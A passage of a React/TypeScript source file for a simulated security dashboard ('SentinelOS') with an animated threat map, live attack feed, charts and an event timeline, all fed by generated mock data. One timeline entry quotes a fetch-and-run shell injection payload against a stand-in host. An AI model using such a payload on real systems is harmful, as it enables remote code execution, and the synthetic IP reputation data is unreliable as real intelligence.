"use client";

import { useCallback, useEffect, useMemo, useRef, useState } from "react";
import { motion, AnimatePresence } from "framer-motion";
import {
  Globe2, ShieldX, ShieldCheck, Activity,
  Pause, Play, Search, Ban, Database, Bug,
  Bot, RefreshCw, Terminal, Radar, KeyRound, FolderTree, Zap, Eye,
  Network, Flag, Clock, Siren,
} from "lucide-react";
import {
  AreaChart, Area, XAxis, YAxis, Tooltip, ResponsiveContainer,
  CartesianGrid,
} from "recharts";
import { toast } from "sonner";

import { GlassCard, SectionHeader, StatTile, Pill } from "../shared";
import { useSentinel } from "@/lib/sentinelos/store";
import {
  GEO_NODES, makeThreat, seedThreats, THREAT_TYPE_LABEL, SEVERITY_META,
} from "@/lib/sentinelos/data";
import type { ThreatEvent, Severity } from "@/lib/sentinelos/types";
import {
  Select, SelectContent, SelectItem, SelectTrigger, SelectValue,
} from "@/components/ui/select";
import { Input } from "@/components/ui/input";
import { Button } from "@/components/ui/button";
import { cn } from "@/lib/utils";

/* ------------------------------------------------------------------ */
/* Helpers                                                            */
/* ------------------------------------------------------------------ */

// Equirectangular projection onto a 1000 x 500 viewBox
const MAP_W = 1000;
const MAP_H = 500;
function project(lng: number, lat: number) {
  return {
    x: ((lng + 180) / 360) * MAP_W,
    y: ((90 - lat) / 180) * MAP_H,
  };
}

// "Your infra" marker — Virginia / US-East-1 area
const INFRA = { lat: 38.5, lng: -77.4, city: "US-EAST-1", countryCode: "US" };

// Threat type → color (CSS var hex from --cy-*)
const TYPE_COLOR: Record<ThreatEvent["type"], string> = {
  sqli: "#22e3ff",
  xss: "#c026ff",
  bruteforce: "#ffb020",
  ddos: "#ff3860",
  "path-traversal": "#8b5cff",
  bot: "#00ffa3",
  csrf: "#ffb020",
  rce: "#ff3860",
  scanning: "#22e3ff",
};

const TYPE_ICON: Record<ThreatEvent["type"], React.ComponentType<{ className?: string }>> = {
  sqli: Database,
  xss: Bug,
  bruteforce: KeyRound,
  ddos: Zap,
  "path-traversal": FolderTree,
  bot: Bot,
  csrf: RefreshCw,
  rce: Terminal,
  scanning: Radar,
};

// Continents as polygons of [lng, lat] coordinates. Hand-tuned but recognizable.
const CONTINENTS: [number, number][][] = [
  // North America (incl. Alaska, Canada, US, Mexico, Central)
  [
    [-168, 65], [-140, 70], [-120, 70], [-90, 75], [-65, 65], [-55, 50],
    [-65, 45], [-75, 35], [-80, 25], [-90, 28], [-97, 25], [-105, 22],
    [-95, 16], [-92, 14], [-100, 18], [-110, 23], [-115, 30], [-122, 37],
    [-124, 48], [-135, 58], [-150, 60], [-168, 65],
  ],
  // Greenland
  [
    [-55, 82], [-25, 82], [-20, 75], [-25, 65], [-45, 60], [-55, 70], [-58, 78],
  ],
  // South America
  [
    [-78, 12], [-65, 8], [-50, 0], [-35, -5], [-40, -23], [-48, -28],
    [-58, -38], [-70, -55], [-75, -50], [-78, -40], [-82, -20], [-80, 0],
  ],
  // Europe (incl. Scandinavia)
  [
    [-10, 36], [0, 43], [10, 45], [15, 38], [28, 41], [35, 45], [40, 50],
    [30, 60], [25, 70], [10, 65], [5, 60], [-8, 55], [-10, 50],
  ],
  // Africa
  [
    [-17, 14], [-10, 30], [10, 33], [25, 32], [35, 30], [40, 18], [50, 12],
    [45, 0], [40, -15], [30, -28], [18, -35], [15, -33], [10, -20],
    [0, -5], [-10, 5], [-17, 12],
  ],
  // Arabian peninsula
  [
    [33, 30], [40, 32], [55, 25], [58, 18], [52, 12], [45, 12], [38, 18], [33, 25],
  ],
  // Russia / Northern Asia
  [
    [30, 60], [60, 70], [100, 75], [145, 70], [170, 65], [180, 68],
    [175, 72], [160, 73], [140, 73], [120, 72], [100, 70], [80, 68],
    [55, 65], [35, 60],
  ],
  // South Asia (India)
  [
    [65, 35], [78, 32], [88, 27], [92, 22], [88, 8], [78, 8], [73, 15], [68, 23],
  ],
  // East Asia (China, Korea, Japan)
  [
    [80, 45], [100, 50], [120, 50], [135, 45], [140, 35], [142, 40],
    [140, 42], [135, 35], [125, 22], [110, 20], [100, 22], [95, 28],
    [85, 35], [80, 40],
  ],
  // Indochina
  [
    [95, 22], [105, 22], [110, 12], [108, 8], [105, 5], [100, 5], [98, 12], [95, 18],
  ],
  // Maritime SE Asia (Indonesia, Philippines)
  [
    [95, 5], [115, 0], [125, -3], [140, -5], [140, -10], [120, -10],
    [105, -8], [95, -5],
  ],
  // Australia
  [
    [113, -22], [125, -15], [140, -12], [150, -25], [148, -38],
    [140, -38], [130, -32], [115, -32], [113, -28],
  ],
];

function buildContinentPath(): string {
  return CONTINENTS.map((poly) => {
    const pts = poly.map(([lng, lat]) => project(lng, lat));
    return (
      pts
        .map((p, i) => `${i === 0 ? "M" : "L"} ${p.x.toFixed(1)} ${p.y.toFixed(1)}`)
        .join(" ") + " Z"
    );
  }).join(" ");
}

// Country code → flag emoji
function flagEmoji(code: string): string {
  if (!code || code.length !== 2) return "🏳️";
  return code
    .toUpperCase()
    .split("")
    .map((c) => String.fromCodePoint(0x1f1e6 + c.charCodeAt(0) - 65))
    .join("");
}

// Relative time formatter ("2s ago", "5m ago")
function relativeTime(ts: number, now: number): string {
  const s = Math.max(0, Math.floor((now - ts) / 1000));
  if (s < 60) return `${s}s ago`;
  const m = Math.floor(s / 60);
  if (m < 60) return `${m}m ago`;
  const h = Math.floor(m / 60);
  if (h < 24) return `${h}h ago`;
  return `${Math.floor(h / 24)}d ago`;
}

// Quadratic bezier midpoint for arcs (lifts arc above the straight line)
function arcGeometry(x1: number, y1: number, x2: number, y2: number) {
  const mx = (x1 + x2) / 2;
  const my = (y1 + y2) / 2;
  const dx = x2 - x1;
  const dy = y2 - y1;
  const dist = Math.hypot(dx, dy) || 1;
  // perpendicular offset (curve lifts by 22% of distance, capped)
  const lift = Math.min(120, dist * 0.22);
  const cx = mx - (dy / dist) * lift;
  const cy = my + (dx / dist) * lift;
  return {
    p0: { x: x1, y: y1 },
    p1: { x: cx, y: cy },
    p2: { x: x2, y: y2 },
    d: `M ${x1.toFixed(1)} ${y1.toFixed(1)} Q ${cx.toFixed(1)} ${cy.toFixed(1)} ${x2.toFixed(1)} ${y2.toFixed(1)}`,
  };
}

function bezierPoint(t: number, p0: { x: number; y: number }, p1: { x: number; y: number }, p2: { x: number; y: number }) {
  const mt = 1 - t;
  return {
    x: mt * mt * p0.x + 2 * mt * t * p1.x + t * t * p2.x,
    y: mt * mt * p0.y + 2 * mt * t * p1.y + t * t * p2.y,
  };
}

// Deterministic IP→intel for stable "lookup" results
function hashStr(s: string): number {
  let h = 2166136261 >>> 0;
  for (let i = 0; i < s.length; i++) {
    h ^= s.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  return h >>> 0;
}

function ipToInt(ip: string): number {
  const parts = ip.split(".").map((p) => parseInt(p, 10));
  if (parts.length === 4 && parts.every((p) => !isNaN(p) && p >= 0 && p <= 255)) {
    return ((parts[0] << 24) | (parts[1] << 16) | (parts[2] << 8) | parts[3]) >>> 0;
  }
  return hashStr(ip);
}

interface IpIntel {
  ip: string;
  reputation: number;
  abuseConfidence: number;
  country: string;
  countryCode: string;
  asn: string;
  org: string;
  openPorts: number[];
  firstSeen: string;
  lastSeen: string;
  attackTypes: ThreatEvent["type"][];
  riskLabel: "Malicious" | "Suspicious" | "Clean";
}

const COUNTRY_NAMES: Record<string, string> = {
  CN: "China", RU: "Russia", UA: "Ukraine", IR: "Iran", BR: "Brazil",
  NG: "Nigeria", IN: "India", ID: "Indonesia", VN: "Vietnam", BG: "Bulgaria",
  US: "United States", DE: "Germany", NL: "Netherlands", KR: "South Korea",
};

function generateIpIntel(ip: string): IpIntel {
  const h = ipToInt(ip);
  const countries = Object.keys(COUNTRY_NAMES);
  const cc = countries[h % countries.length];
  const country = COUNTRY_NAMES[cc];
  const abuse = 30 + (h % 70); // 30–99
  const reputation = Math.max(1, 100 - abuse);
  // Use unsigned right shift so indices stay non-negative even for h ≥ 2^31
  const ports = [22, 80, 443, 8080, 3389].filter((_, i) => (h >>> i) & 1);
  if (ports.length === 0) ports.push(80, 443);
  const allTypes: ThreatEvent["type"][] = [
    "sqli", "xss", "bruteforce", "ddos", "path-traversal", "bot", "csrf", "rce", "scanning",
  ];
  const atk: ThreatEvent["type"][] = [];
  for (let i = 0; i < 3; i++) {
    const t = allTypes[(h >>> (i * 4)) % allTypes.length];
    if (t && !atk.includes(t)) atk.push(t);
  }
  // Safety: always have at least one entry
  if (atk.length === 0) atk.push("sqli");
  const daysAgo = 1 + (h % 400);
  const firstSeen = new Date(Date.now() - daysAgo * 24 * 3600 * 1000).toISOString().slice(0, 10);
  const lastSeen = new Date(Date.now() - (h % 36) * 3600 * 1000).toISOString().slice(0, 16).replace("T", " ") + " UTC";
  const risk: IpIntel["riskLabel"] = abuse >= 75 ? "Malicious" : abuse >= 45 ? "Suspicious" : "Clean";
  return {
    ip,
    reputation,
    abuseConfidence: abuse,
    country,
    countryCode: cc,
    asn: `AS${10000 + (h % 60000)}`,
    org: ["Bulletproof Hosting LLC", "Tor Exit Relay", "DigitalOcean LLC", "OVH SAS", "Choopa LLC", "Bodis LLC"][h % 6],
    openPorts: ports,
    firstSeen,
    lastSeen,
    attackTypes: atk,
    riskLabel: risk,
  };
}

/* ------------------------------------------------------------------ */
/* Sub-component: Animated attack arc                                 */
/* ------------------------------------------------------------------ */

interface ArcData {
  id: string;
  d: string;
  color: string;
  label: string;
  severity: Severity;
  targetX: number;
  targetY: number;
  p0: { x: number; y: number };
  p1: { x: number; y: number };
  p2: { x: number; y: number };
}

function AttackArc({ arc, onDone }: { arc: ArcData; onDone: (id: string) => void }) {
  // Pre-compute 12 keyframes along the bezier for the traveling projectile
  const kfs = Array.from({ length: 12 }, (_, i) => {
    const t = i / 11;
    return bezierPoint(t, arc.p0, arc.p1, arc.p2);
  });
  const cxKeyframes = kfs.map((p) => p.x);
  const cyKeyframes = kfs.map((p) => p.y);

  return (
    <g>
      {/* Faint persistent trail behind the arc */}
      <path
        d={arc.d}
        fill="none"
        stroke={arc.color}
        strokeWidth={0.6}
        strokeOpacity={0.18}
      />
      {/* Drawn glowing arc */}
      <motion.path
        d={arc.d}
        fill="none"
        stroke={arc.color}
        strokeWidth={1.5}
        strokeLinecap="round"
        initial={{ pathLength: 0, opacity: 0 }}
        animate={{ pathLength: 1, opacity: [0, 1, 1, 0.6] }}
        transition={{ duration: 1.4, ease: "easeInOut", times: [0, 0.15, 0.75, 1] }}
        style={{ filter: `drop-shadow(0 0 5px ${arc.color})` }}
      />
      {/* Traveling projectile */}
      <motion.circle
        r={3}
        fill={arc.color}
        initial={{ cx: arc.p0.x, cy: arc.p0.y, opacity: 0 }}
        animate={{
          cx: cxKeyframes,
          cy: cyKeyframes,
          opacity: [0, 1, 1, 0],
        }}
        transition={{ duration: 1.4, ease: "easeInOut", times: [0, 0.1, 0.8, 1] }}
        style={{ filter: `drop-shadow(0 0 6px ${arc.color})` }}
      />
      {/* Impact ripple — expanding ring */}
      <motion.circle
        cx={arc.targetX}
        cy={arc.targetY}
        r={4}
        fill="none"
        stroke={arc.color}
        strokeWidth={1.5}
        initial={{ scale: 0.2, opacity: 0 }}
        animate={{ scale: [0.2, 4, 6], opacity: [0, 0.9, 0] }}
        transition={{ duration: 1.2, delay: 1.3, ease: "easeOut" }}
        onAnimationComplete={() => onDone(arc.id)}
        style={{ transformOrigin: `${arc.targetX}px ${arc.targetY}px` }}
      />
      {/* Impact flash */}
      <motion.circle
        cx={arc.targetX}
        cy={arc.targetY}
        r={5}
        fill={arc.color}
        initial={{ scale: 0, opacity: 0 }}
        animate={{ scale: [0, 2.2, 0], opacity: [0, 1, 0] }}
        transition={{ duration: 0.6, delay: 1.3, ease: "easeOut" }}
        style={{ transformOrigin: `${arc.targetX}px ${arc.targetY}px` }}
      />
    </g>
  );
}

/* ------------------------------------------------------------------ */
/* Sub-component: Global Threat Map (HERO)                            */
/* ------------------------------------------------------------------ */

function GlobalThreatMap() {
  const continentPath = useMemo(() => buildContinentPath(), []);
  const [arcs, setArcs] = useState<ArcData[]>([]);
  const [paused, setPaused] = useState(false);
  const idRef = useRef(0);

  const infraPos = project(INFRA.lng, INFRA.lat);

  // Normalize attack counts for dot sizing
  const maxAttacks = Math.max(...GEO_NODES.map((n) => n.attacks));

  // Spawn arcs
  useEffect(() => {
    if (paused) return;
    const spawn = () => {
      const src = GEO_NODES[Math.floor(Math.random() * GEO_NODES.length)];
      const srcPos = project(src.lng, src.lat);
      const types = Object.keys(TYPE_COLOR) as ThreatEvent["type"][];
      const type = types[Math.floor(Math.random() * types.length)];
      const severities: Severity[] = ["critical", "high", "medium", "low", "info"];
      const severity = severities[Math.floor(Math.random() * severities.length)];
      const id = `arc-${idRef.current++}`;
      const geo = arcGeometry(srcPos.x, srcPos.y, infraPos.x, infraPos.y);
      const arc: ArcData = {
        id,
        d: geo.d,
        color: TYPE_COLOR[type],
        label: THREAT_TYPE_LABEL[type],
        severity,
        targetX: infraPos.x,
        targetY: infraPos.y,
        p0: geo.p0,
        p1: geo.p1,
        p2: geo.p2,
      };
      setArcs((prev) => [...prev.slice(-8), arc]); // keep max 9 alive
    };
    spawn(); // initial
    const id = setInterval(spawn, 1500);
    return () => clearInterval(id);
  }, [paused, infraPos.x, infraPos.y]);

  const removeArc = useCallback((id: string) => {
    setArcs((prev) => prev.filter((a) => a.id !== id));
  }, []);

  // Build meridian/parallel grid lines for the radar backdrop
  const lngLines = Array.from({ length: 7 }, (_, i) => (i + 1) * 45 - 180); // every 30°, 6 lines
  const latLines = Array.from({ length: 5 }, (_, i) => 60 - i * 30); // 60..-60

  return (
    <GlassCard className="relative overflow-hidden p-0">
      {/* header strip */}
      <div className="flex flex-wrap items-center justify-between gap-2 border-b border-white/5 px-4 py-3">
        <div className="flex items-center gap-2">
          <Globe2 className="h-4 w-4 accent-cyan" />
          <h3 className="font-mono text-sm font-semibold tracking-wide">GLOBAL THREAT MAP</h3>
          <span className="hidden font-mono text-[10px] uppercase tracking-wider text-muted-foreground sm:inline">
            · real-time attack telemetry
          </span>
        </div>
        <div className="flex items-center gap-2">
          <Pill tone="red">
            <span className="pulse-dot inline-block h-1.5 w-1.5 rounded-full bg-current align-middle" />
            TRACKING
          </Pill>
          <Button
            variant="outline"
            size="sm"
            className="h-7 gap-1.5 border-white/10 bg-white/[0.03] px-2 text-[11px] font-mono"
            onClick={() => setPaused((p) => !p)}
            aria-label={paused ? "Resume map animation" : "Pause map animation"}
            aria-pressed={paused}
          >
            {paused ? <Play className="h-3 w-3" /> : <Pause className="h-3 w-3" />}
            {paused ? "RESUME" : "PAUSE"}
          </Button>
        </div>
      </div>

      {/* map surface */}
      <div className="relative aspect-[2/1] w-full overflow-hidden">
        {/* radar grid backdrop */}
        <div aria-hidden className="absolute inset-0 cyber-grid opacity-60" />
        <div aria-hidden className="absolute inset-0 scanline opacity-40" />

        <svg
          viewBox={`0 0 ${MAP_W} ${MAP_H}`}
          preserveAspectRatio="xMidYMid meet"
          className="absolute inset-0 h-full w-full"
          role="img"
          aria-label="Global threat map showing real-time attack sources and trajectories"
        >
          <defs>
            <radialGradient id="infra-glow" cx="50%" cy="50%" r="50%">
              <stop offset="0%" stopColor="#00ffa3" stopOpacity="0.8" />
              <stop offset="100%" stopColor="#00ffa3" stopOpacity="0" />
            </radialGradient>
            <linearGradient id="continent-fill" x1="0" y1="0" x2="0" y2="1">
              <stop offset="0%" stopColor="rgba(34,227,255,0.10)" />
              <stop offset="100%" stopColor="rgba(34,227,255,0.04)" />
            </linearGradient>
          </defs>

          {/* meridians / parallels */}
          <g stroke="rgba(34,227,255,0.08)" strokeWidth="0.5">
            {lngLines.map((lng) => {
              const { x } = project(lng, 0);
              return <line key={`lng-${lng}`} x1={x} y1={0} x2={x} y2={MAP_H} />;
            })}
            {latLines.map((lat) => {
              const { y } = project(0, lat);
              return <line key={`lat-${lat}`} x1={0} y1={y} x2={MAP_W} y2={y} />;
            })}
          </g>

          {/* continents */}
          <path
            d={continentPath}
            fill="url(#continent-fill)"
            stroke="rgba(34,227,255,0.35)"
            strokeWidth="0.7"
            strokeLinejoin="round"
          />

          {/* concentric radar circles around infra */}
          <g stroke="rgba(0,255,163,0.18)" fill="none" strokeWidth="0.6">
            {[80, 160, 240, 320].map((r) => (
              <circle key={r} cx={infraPos.x} cy={infraPos.y} r={r} />
            ))}
          </g>
          {/* sweeping radar pulse */}
          <motion.circle
            cx={infraPos.x}
            cy={infraPos.y}
            r={80}
            fill="none"
            stroke="rgba(0,255,163,0.5)"
            strokeWidth="1"
            initial={{ scale: 0.1, opacity: 0.7 }}
            animate={{ scale: 4, opacity: 0 }}
            transition={{ duration: 4, repeat: Infinity, ease: "easeOut" }}
            style={{ transformOrigin: `${infraPos.x}px ${infraPos.y}px` }}
          />

          {/* animated attack arcs */}
          <g>
            <AnimatePresence>
              {arcs.map((arc) => (
                <g key={arc.id}>
                  <AttackArc arc={arc} onDone={removeArc} />
                </g>
              ))}
            </AnimatePresence>
          </g>

          {/* attack source nodes */}
          {GEO_NODES.map((node) => {
            const p = project(node.lng, node.lat);
            const r = 2.5 + (node.attacks / maxAttacks) * 4.5;
            const color = TYPE_COLOR[node.topType];
            return (
              <g key={node.city}>
                {/* pulsing halo */}
                <motion.circle
                  cx={p.x}
                  cy={p.y}
                  r={r}
                  fill={color}
                  fillOpacity={0.18}
                  initial={{ scale: 1, opacity: 0.7 }}
                  animate={{ scale: [1, 2.6, 1], opacity: [0.7, 0, 0.7] }}
                  transition={{ duration: 2.4, repeat: Infinity, ease: "easeInOut" }}
                  style={{ transformOrigin: `${p.x}px ${p.y}px` }}
                />
                <circle
                  cx={p.x}
                  cy={p.y}
                  r={r}
                  fill={color}
                  style={{ filter: `drop-shadow(0 0 4px ${color})` }}
                />
                <circle cx={p.x} cy={p.y} r={r * 0.4} fill="#fff" fillOpacity={0.9} />
              </g>
            );
          })}

          {/* "Your Infra" target marker */}
          <g>
            <circle cx={infraPos.x} cy={infraPos.y} r={28} fill="url(#infra-glow)" />
            <motion.circle
              cx={infraPos.x}
              cy={infraPos.y}
              r={6}
              fill="none"
              stroke="#00ffa3"
              strokeWidth="1.5"
              initial={{ scale: 1, opacity: 0.9 }}
              animate={{ scale: [1, 3], opacity: [0.9, 0] }}
              transition={{ duration: 1.8, repeat: Infinity, ease: "easeOut" }}
              style={{ transformOrigin: `${infraPos.x}px ${infraPos.y}px` }}
            />
            <circle
              cx={infraPos.x}
              cy={infraPos.y}
              r={4}
              fill="#00ffa3"
              style={{ filter: "drop-shadow(0 0 6px #00ffa3)" }}
            />
            <text
              x={infraPos.x}
              y={infraPos.y - 12}
              fill="#00ffa3"
              fontSize="10"
              fontFamily="monospace"
              textAnchor="middle"
              style={{ textShadow: "0 0 6px rgba(0,255,163,0.8)" }}
            >
              YOUR INFRA
            </text>
          </g>
        </svg>

        {/* Legend */}
        <div className="pointer-events-none absolute bottom-2 left-2 flex flex-wrap gap-1.5 rounded-md border border-white/10 bg-black/40 px-2 py-1.5 backdrop-blur-sm">
          {(Object.keys(TYPE_COLOR) as ThreatEvent["type"][]).slice(0, 6).map((t) => (
            <span key={t} className="flex items-center gap-1 font-mono text-[9px] text-muted-foreground">
              <span
                className="inline-block h-1.5 w-1.5 rounded-full"
                style={{ background: TYPE_COLOR[t], boxShadow: `0 0 4px ${TYPE_COLOR[t]}` }}
              />
              {THREAT_TYPE_LABEL[t]}
            </span>
          ))}
        </div>

        {/* Top-right coords HUD */}
        <div className="pointer-events-none absolute right-2 top-2 rounded-md border border-white/10 bg-black/40 px-2 py-1 font-mono text-[9px] uppercase tracking-wider text-muted-foreground backdrop-blur-sm">
          <span className="accent-emerald">●</span> US-EAST-1 · {GEO_NODES.length} sources tracked
        </div>
      </div>
    </GlassCard>
  );
}

/* ------------------------------------------------------------------ */
/* Sub-component: Live attack feed                                    */
/* ------------------------------------------------------------------ */

function AttackFeed() {
  const [threats, setThreats] = useState<ThreatEvent[]>([]);
  const [paused, setPaused] = useState(false);
  const [now, setNow] = useState(Date.now());
  const setGlobalMetrics = useSentinel((s) => s.setGlobalMetrics);

  // Seed initial feed
  useEffect(() => {
    setThreats(seedThreats(12));
  }, []);

  // Ticking "now" for relative time
  useEffect(() => {
    const id = setInterval(() => setNow(Date.now()), 1000);
    return () => clearInterval(id);
  }, []);

  // Stream new threats
  useEffect(() => {
    if (paused) return;
    const id = setInterval(() => {
      const t = makeThreat();
      setThreats((prev) => [t, ...prev].slice(0, 40));
      // global live counter sync (occasional)
      if (Math.random() > 0.5) {
        setGlobalMetrics({
          activeThreats: Math.max(1, 8 + Math.floor(Math.random() * 16)),
        });
      }
    }, 2000);
    return () => clearInterval(id);
  }, [paused, setGlobalMetrics]);

  return (
    <GlassCard className="flex h-full flex-col p-0">
      <div className="flex items-center justify-between border-b border-white/5 px-4 py-3">
        <div className="flex items-center gap-2">
          <Activity className="h-4 w-4 accent-red" />
          <h3 className="font-mono text-sm font-semibold tracking-wide">LIVE ATTACK FEED</h3>
        </div>
        <Button
          variant="outline"
          size="sm"
          className="h-7 gap-1.5 border-white/10 bg-white/[0.03] px-2 text-[11px] font-mono"
          onClick={() => setPaused((p) => !p)}
          aria-label={paused ? "Resume attack feed stream" : "Pause attack feed stream"}
          aria-pressed={paused}
        >
          {paused ? <Play className="h-3 w-3" /> : <Pause className="h-3 w-3" />}
          {paused ? "RESUME" : "PAUSE"}
        </Button>
      </div>

      <div
        className="max-h-[520px] flex-1 overflow-y-auto scrollbar-thin"
        role="log"
        aria-live="polite"
        aria-label="Live attack events"
      >
        <AnimatePresence initial={false}>
          {threats.map((t, idx) => {
            const sevMeta = SEVERITY_META[t.severity];
            const sevBorder =
              t.severity === "critical" ? "border-l-red-500"
              : t.severity === "high" ? "border-l-orange-500"
              : t.severity === "medium" ? "border-l-amber-500"
              : t.severity === "low" ? "border-l-cyan-500"
              : "border-l-violet-500";
            const Icon = TYPE_ICON[t.type];
            return (
              <motion.div
                key={t.id}
                layout
                initial={{ opacity: 0, x: -16, height: 0 }}
                animate={{ opacity: 1, x: 0, height: "auto" }}
                exit={{ opacity: 0, height: 0 }}
                transition={{ duration: 0.35, ease: [0.22, 1, 0.36, 1] }}
                className={cn(
                  "flex items-center gap-3 border-b border-white/5 border-l-2 px-3 py-2.5",
                  sevBorder,
                  idx === 0 && "bg-white/[0.03]"
                )}
              >
                <Icon className="h-4 w-4 shrink-0" style={{ color: TYPE_COLOR[t.type] }} aria-hidden />
                <div className="min-w-0 flex-1">
                  <div className="flex items-center gap-2">
                    <span className="truncate font-mono text-xs font-semibold" style={{ color: TYPE_COLOR[t.type] }}>
                      {THREAT_TYPE_LABEL[t.type]}
                    </span>
                    {idx === 0 && !paused && (
                      <span className="shrink-0 rounded bg-cyan-500/10 px-1 font-mono text-[9px] uppercase accent-cyan ring-1 ring-cyan-500/30">
                        new
                      </span>
                    )}
                  </div>
                  <div className="mt-0.5 flex flex-wrap items-center gap-x-2 gap-y-0.5 font-mono text-[10px] text-muted-foreground">
                    <span className="flex items-center gap-1">
                      <span aria-hidden>{flagEmoji(t.countryCode)}</span>
                      <span className="accent-cyan">{t.sourceIp}</span>
                    </span>
                    <span className="text-muted-foreground/40">→</span>
                    <code className="rounded bg-white/5 px-1 text-[10px] text-foreground/80">{t.target}</code>
                  </div>
                </div>
                <div className="flex shrink-0 flex-col items-end gap-1">
                  {t.blocked ? (
                    <span className="rounded bg-emerald-500/10 px-1.5 py-0.5 font-mono text-[10px] uppercase accent-emerald ring-1 ring-emerald-500/30">
                      Blocked
                    </span>
                  ) : (
                    <span className="rounded bg-red-500/10 px-1.5 py-0.5 font-mono text-[10px] uppercase accent-red ring-1 ring-red-500/30">
                      Allowed
                    </span>
                  )}
                  <span className="font-mono text-[9px] text-muted-foreground tabular-nums">
                    {relativeTime(t.timestamp, now)}
                  </span>
                </div>
              </motion.div>
            );
          })}
        </AnimatePresence>
        {threats.length === 0 && (
          <div className="p-6 text-center font-mono text-xs text-muted-foreground">
            Awaiting telemetry…
          </div>
        )}
      </div>
    </GlassCard>
  );
}

/* ------------------------------------------------------------------ */
/* Sub-component: Attack Analytics (stacked area chart)               */
/* ------------------------------------------------------------------ */

function AttackAnalytics() {
  const data = useMemo(() => {
    const types: ThreatEvent["type"][] = ["sqli", "xss", "bruteforce", "ddos"];
    // 24 hourly buckets
    return Array.from({ length: 24 }, (_, h) => {
      const hour = (new Date().getHours() - 23 + h + 24) % 24;
      const base = 30 + Math.sin(h / 3) * 18 + (h >= 14 && h <= 22 ? 25 : 0);
      const row: Record<string, number | string> = {
        hour: `${String(hour).padStart(2, "0")}:00`,
      };
      for (const ty of types) {
        const seed = (h * 7 + ty.charCodeAt(0)) % 11;
        row[ty] = Math.max(0, Math.round(base + seed * 4 + Math.random() * 12));
      }
      return row;
    });
  }, []);

  const types: ThreatEvent["type"][] = ["sqli", "xss", "bruteforce", "ddos"];

  return (
    <GlassCard className="p-5">
      <div className="mb-4 flex items-center justify-between">
        <div className="flex items-center gap-2">
          <Activity className="h-4 w-4 accent-magenta" />
          <h3 className="font-mono text-sm font-semibold tracking-wide">ATTACK ANALYTICS</h3>
        </div>
        <span className="font-mono text-[10px] uppercase tracking-wider text-muted-foreground">last 24h</span>
      </div>
      <div className="h-[260px] w-full">
        <ResponsiveContainer width="100%" height="100%">
          <AreaChart data={data} margin={{ top: 6, right: 8, left: -16, bottom: 0 }}>
            <defs>
              {types.map((t) => (
                <linearGradient key={t} id={`grad-${t}`} x1="0" y1="0" x2="0" y2="1">
                  <stop offset="0%" stopColor={TYPE_COLOR[t]} stopOpacity={0.55} />
                  <stop offset="100%" stopColor={TYPE_COLOR[t]} stopOpacity={0.02} />
                </linearGradient>
              ))}
            </defs>
            <CartesianGrid stroke="rgba(255,255,255,0.06)" strokeDasharray="3 3" />
            <XAxis
              dataKey="hour"
              stroke="rgba(255,255,255,0.4)"
              tick={{ fill: "rgba(255,255,255,0.45)", fontSize: 10, fontFamily: "monospace" }}
              tickLine={false}
              axisLine={{ stroke: "rgba(255,255,255,0.1)" }}
              interval={3}
            />
            <YAxis
              stroke="rgba(255,255,255,0.4)"
              tick={{ fill: "rgba(255,255,255,0.45)", fontSize: 10, fontFamily: "monospace" }}
              tickLine={false}
              axisLine={{ stroke: "rgba(255,255,255,0.1)" }}
              width={40}
            />
            <Tooltip
              contentStyle={{
                background: "rgba(12,10,26,0.95)",
                border: "1px solid rgba(34,227,255,0.3)",
                borderRadius: 8,
                fontSize: 12,
                fontFamily: "monospace",
                color: "#fff",
                backdropFilter: "blur(8px)",
              }}
              labelStyle={{ color: "#22e3ff", marginBottom: 4 }}
            />
            {types.map((t) => (
              <Area
                key={t}
                type="monotone"
                dataKey={t}
                name={THREAT_TYPE_LABEL[t]}
                stackId="1"
                stroke={TYPE_COLOR[t]}
                strokeWidth={1.5}
                fill={`url(#grad-${t})`}
              />
            ))}
          </AreaChart>
        </ResponsiveContainer>
      </div>
      {/* legend */}
      <div className="mt-3 flex flex-wrap gap-3">
        {types.map((t) => (
          <span key={t} className="flex items-center gap-1.5 font-mono text-[10px] text-muted-foreground">
            <span
              className="inline-block h-2 w-2 rounded-sm"
              style={{ background: TYPE_COLOR[t], boxShadow: `0 0 4px ${TYPE_COLOR[t]}` }}
            />
            {THREAT_TYPE_LABEL[t]}
          </span>
        ))}
      </div>
    </GlassCard>
  );
}

/* ------------------------------------------------------------------ */
/* Sub-component: Attack Timeline (vertical event timeline)           */
/* ------------------------------------------------------------------ */

interface TimelineEvent {
  id: string;
  time: string;
  title: string;
  detail: string;
  severity: Severity;
  icon: React.ComponentType<{ className?: string }>;
}

function AttackTimeline() {
  const events: TimelineEvent[] = useMemo(
    () => [
      {
        id: "tl-1",
        time: "14:32",
        title: "DDoS mitigated · 41 Gbps",
        detail: "SYN flood from botnet (1,840 nodes) absorbed by edge scrubbing.",
        severity: "critical",
        icon: Zap,
      },
      {
        id: "tl-2",
        time: "13:58",
        title: "Credential stuffing blocked · AS14061",
        detail: "9,400 login attempts against /api/login from 23.94.28.0/24.",
        severity: "high",
        icon: KeyRound,
      },
      {
        id: "tl-3",
        time: "12:41",
        title: "SQLi probe → quarantined",
        detail: "Boolean-blind SQLi against /api/user blocked; IP added to denylist.",
        severity: "critical",
        icon: Database,
      },
      {
        id: "tl-4",
        time: "11:09",
        title: "Scanner fingerprint dropped",
        detail: "masscan sweep from 45.137.21.9 — port 443, fingerprint cached.",
        severity: "medium",
        icon: Radar,
      },
      {
        id: "tl-5",
        time: "10:17",
        title: "Bot scrape throttled · /pricing",
        detail: "Headless Chrome /24 from AS14061 rate-limited at 10 req/min.",
        severity: "low",
        icon: Bot,
      },
      {
        id: "tl-6",
        time: "09:03",
        title: "RCE attempt blocked · /download",
        detail: "Shell injection $(curl evil.sh|sh) on file param blocked by WAF.",
        severity: "critical",
        icon: Terminal,
      },
    ],
    []
  );

  return (
    <GlassCard className="p-5">
      <div className="mb-4 flex items-center justify-between">
        <div className="flex items-center gap-2">
          <Siren className="h-4 w-4 accent-amber" />
          <h3 className="font-mono text-sm font-semibold tracking-wide">ATTACK TIMELINE</h3>
        </div>
        <span className="font-mono text-[10px] uppercase tracking-wider text-muted-foreground">today</span>
      </div>
      <ol className="relative max-h-[260px] overflow-y-auto scrollbar-thin pr-2">
        {/* vertical line */}
        <span
          aria-hidden
          className="absolute left-3 top-1 bottom-1 w-px bg-gradient-to-b from-red-500/50 via-amber-500/40 to-cyan-500/40"
        />
        {events.map((ev, i) => {
          const sevMeta = SEVERITY_META[ev.severity];
          const sevColor =
            ev.severity === "critical" ? "#ff3860"
            : ev.severity === "high" ? "#ffb020"
            : ev.severity === "medium" ? "#ffb020"
